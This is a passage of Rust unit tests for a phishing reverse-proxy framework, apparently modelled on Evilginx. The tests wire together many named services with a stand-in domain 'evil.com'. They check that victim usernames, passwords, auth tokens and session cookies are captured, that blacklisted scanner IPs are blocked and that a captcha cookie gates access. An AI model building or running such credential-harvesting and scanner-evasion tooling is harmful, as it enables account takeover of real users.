        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            session_repo, phishlet_repo, lure_repo, rewriter, defense_service, config_service, siren_service, create_mock_notification_service(), ragnarok_service, valkyrie_service, smishing_service, puppeteer_service, ghost_service, hydra_service, zeus_service, void_service, venom_service, chameleon_service, titan_service, harpy_service, medusa_service, rondo_service, "evil.com".to_string()
        );
        
        // Host has no match in mock phishlet
        // Host has no match in mock phishlet
        // Wait, create_mock_phishlet has "accounts" and "www" subs.
        let instruction = service.handle_request("unknown.evil.com", "/", "127.0.0.1", "Mozilla", vec![], None).await;
        // Should block
        if let Ok(ProxyInstruction::Block) = instruction {
            // ok
        } else {
             panic!("Expected Block, got {:?}", instruction);
        }
    }
    
    #[tokio::test]
    async fn test_harvester_capture() {
        // Setup Phishlet with Regex Rules
        let username_key = regex::Regex::new("user=").unwrap();
        let username_search = regex::Regex::new("user=([^&]*)").unwrap();
        let password_key = regex::Regex::new("pass=").unwrap();
        let password_search = regex::Regex::new("pass=([^&]*)").unwrap();
        
        let token_search = regex::Regex::new("token:\"([^\"]*)").unwrap();
        let cookie_key = regex::Regex::new("session_id").unwrap();

        let phishlet = Phishlet {
            name: "test".to_string(),
            proxy_hosts: vec![],
            login: crate::domain::model::LoginConfig { domain: "test.com".to_string(), path: "/".to_string() },
            js_inject: vec![],
            cookie_auth_tokens: std::collections::HashMap::from([
                ("test.com".to_string(), vec![cookie_key])
            ]),
            body_auth_tokens: std::collections::HashMap::from([
                ("test.com".to_string(), crate::domain::model::BodyAuthToken {
                    name: "auth_token".to_string(),
                    search: token_search,
                })
            ]),
            credentials: Some(crate::domain::model::Credentials {
                username: crate::domain::model::CredentialField {
                    key: username_key,
                    search: username_search,
                    field_type: "post".to_string(),
                },
                password: crate::domain::model::CredentialField {
                    key: password_key,
                    search: password_search,
                    field_type: "post".to_string(),
                },
                custom: vec![],
            }),
            botguard: None,
            phantom: None,
        };

        let mut session = Session::new("test".to_string(), "127.0.0.1".to_string(), "Mozilla".to_string(), None);
        let lure_repo = Arc::new(MockLureRepo);
        let defense_service = create_test_defense_service(false);
        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));
        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service, apex_service));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        
        // Mock paths for tests
        let temp_path = PathBuf::from("/tmp");
        
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap()); // Unwrap Void Result
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) }),
            Arc::new(MockPhishletRepo),
            lure_repo,
            rewriter,
            defense_service,
            config_service,
            siren_service,
            create_mock_notification_service(),
            ragnarok_service,
            valkyrie_service,
            smishing_service,
            puppeteer_service,
            ghost_service,
            hydra_service,
            zeus_service,
            void_service,
            venom_service,
            chameleon_service,
            titan_service,
            harpy_service,
            medusa_service,
            rondo_service,
            "evil.com".to_string()
        );

        // 1. Test Credential Capture (POST Body)
        let body = "user=victim&pass=secret123&misc=data";
        service.scan_credentials(body, &mut session, &phishlet);
        
        assert_eq!(session.username, Some("victim".to_string()));
        assert_eq!(session.password, Some("secret123".to_string()));
        assert_eq!(session.state, crate::domain::model::SessionState::Authenticated);

        // 2. Test Token Capture (Body)
        let resp_body = "<html><script>var config = {token:\"abcdef-12345\"};</script></html>";
        let cookies = vec![];
        service.scan_tokens(resp_body, &cookies, &mut session, &phishlet);
        
        assert_eq!(session.body_tokens.get("auth_token"), Some(&"abcdef-12345".to_string()));

        // 3. Test Token Capture (Cookie)
        let resp_cookies = vec![("session_id".to_string(), "xyz-987".to_string())];
        service.scan_tokens("", &resp_cookies, &mut session, &phishlet);
        
        if let Some(domain_cookies) = session.cookie_tokens.get("test.com") {
            if let Some(token) = domain_cookies.get("session_id") {
                assert_eq!(token.value, "xyz-987");
            } else {
                panic!("Cookie 'session_id' not captured");
            }
        } else {
            panic!("Domain 'test.com' cookies not found");
        }
    }

    #[tokio::test]
    async fn test_aegis_blacklist() {
        // Setup Blacklist Repo to Block IP
        let blacklist_repo = Arc::new(SelectiveBlacklistRepo { blocked_ip: "66.66.66.66".to_string() });
        let geoip = Arc::new(GeoIpService::new("invalid.mmdb", "invalid.mmdb"));
        let defense_service = Arc::new(DefenseService::new(blacklist_repo, geoip));
        let lure_repo = Arc::new(MockLureRepo);
        
        let session_repo = Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) });
        let phishlet_repo = Arc::new(MockPhishletRepo);
        
        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));

        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service, apex_service));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        
        let temp_path = PathBuf::from("/tmp");
        
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap());
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let rondo_service = Arc::new(RondoService::new());
        let service = PhishingService::new(
            session_repo, 
            phishlet_repo, 
            lure_repo,
            rewriter,
            defense_service, 
            config_service,
            siren_service,
            create_mock_notification_service(),
            ragnarok_service,
            valkyrie_service,
            smishing_service,
            puppeteer_service,
            ghost_service,
            hydra_service,
            zeus_service,
            void_service,
            venom_service,
            chameleon_service,
            titan_service,
            harpy_service,
            medusa_service,
            rondo_service,
            "evil.com".to_string()
        );

        // 1. Test Blocked IP
        let instruction = service.handle_request("accounts.evil.com", "/", "66.66.66.66", "Scanner/1.0", vec![], None).await;
        match instruction {
            Ok(ProxyInstruction::Block) => {}, // Pass
            _ => panic!("Expected Block for blacklisted IP"),
        }

        // 2. Test Allowed IP
        let instruction = service.handle_request("accounts.evil.com", "/login", "127.0.0.1", "Mozilla", vec![], None).await;
        match instruction {
            Ok(ProxyInstruction::Allow(_, _)) => {}, // Pass
            Ok(other) => panic!("Expected Allow for clean IP, got: {:?}", other),
            Err(e) => panic!("Error: {}", e),
        }
    }

    #[tokio::test]
    async fn test_botguard_interception() {
        let session_repo = Arc::new(MockSessionRepo { sessions: TokioMutex::new(vec![]) });

        let lure_repo = Arc::new(MockLureRepo);
        let defense_service = create_test_defense_service(false);
        
        // Custom Phishlet with Botguard
        struct MockBotguardPhishletRepo;
        #[async_trait::async_trait]
    impl PhishletRepository for MockBotguardPhishletRepo {
            async fn find_by_name(&self, _name: &str) -> anyhow::Result<Option<Phishlet>> { Ok(None) }
            async fn list_all(&self) -> anyhow::Result<Vec<Phishlet>> { 
                 Ok(vec![Phishlet {
                    name: "guarded".to_string(),
                    proxy_hosts: vec![
                        crate::domain::model::ProxyHost {
                            phish_sub: "secure".to_string(),
                            orig_sub: "secure".to_string(),
                            domain: "bank.com".to_string(),
                            session: true,
                            is_landing: true,
                        }
                    ],
                    login: crate::domain::model::LoginConfig { domain: "bank.com".to_string(), path: "/login".to_string() },
                    js_inject: vec![],
                    cookie_auth_tokens: std::collections::HashMap::new(),
                    body_auth_tokens: std::collections::HashMap::new(),
                    credentials: None,
                    botguard: Some(crate::domain::model::BotguardConfig { enabled: true, site_key: "k".to_string(), secret_key: "s".to_string() }),
                    phantom: None,
                }])
            }
            async fn save(&self, _phishlet: Phishlet) -> anyhow::Result<()> { Ok(()) }
        }

        let phantom_service = Arc::new(PhantomService::new());
        let siren_service = Arc::new(SirenService::new(Some("sk-test".to_string()), None));

        let apex_service = Arc::new(ApexService::new());
        let rewriter = Arc::new(Rewriter::new("evil.com".to_string(), phantom_service.clone(), apex_service.clone()));
        let config_service = Arc::new(ConfigService::new());
        let ragnarok_service = Arc::new(RagnarokService::new());
        
        let temp_path = PathBuf::from("/tmp");
        
        let valkyrie_service = Arc::new(ValkyrieService::new(&temp_path));
        let smishing_service = Arc::new(SmishingService::new());
        let puppeteer_service = Arc::new(PuppeteerService::new());
        let ghost_service = Arc::new(GhostService::new(temp_path.clone()));
        let hydra_service = Arc::new(HydraService::new(temp_path.clone()).unwrap());
        let zeus_service = Arc::new(ZeusService::new());
        let void_service = Arc::new(VoidService::new().unwrap());
        let venom_service = Arc::new(VenomService::new());
        let chameleon_service = Arc::new(ChameleonService::new());
        let titan_service = Arc::new(TitanService::new());
        let harpy_service = Arc::new(HarpyService::new());
        let rondo_service = Arc::new(RondoService::new());
        let medusa_service = Arc::new(MedusaService::new());

        let service = PhishingService::new(
            session_repo, 
            Arc::new(MockBotguardPhishletRepo), 
            lure_repo, 
            rewriter,
            defense_service, 
            config_service,
            siren_service,
            create_mock_notification_service(),
            ragnarok_service,
            valkyrie_service,
            smishing_service,
            puppeteer_service,
            ghost_service,
            hydra_service,
            zeus_service,
            void_service,
            venom_service,
            chameleon_service,
            titan_service,
            harpy_service,
            medusa_service,
            rondo_service,
            "evil.com".to_string()
        );
        
        // 1. Request without cookie -> ShowCaptcha
        let instruction = service.handle_request("secure.evil.com", "/login", "127.0.0.1", "Mozilla", vec![], None).await;
        match instruction {
            Ok(ProxyInstruction::ShowCaptcha) => {},
            Ok(other) => panic!("Expected ShowCaptcha, got: {:#?}", other),
            Err(e) => panic!("Error: {}", e),
        }

        // 2. Request WITH cookie -> Allow
        let cookies = vec![("aegis_guard".to_string(), "VERIFIED".to_string())];
        let instruction = service.handle_request("secure.evil.com", "/login", "127.0.0.1", "Mozilla", cookies, None).await;
        match instruction {
            Ok(ProxyInstruction::Allow(_, _)) => {},
            _ => panic!("Expected Allow when cookie matches"),
        }
    }
}
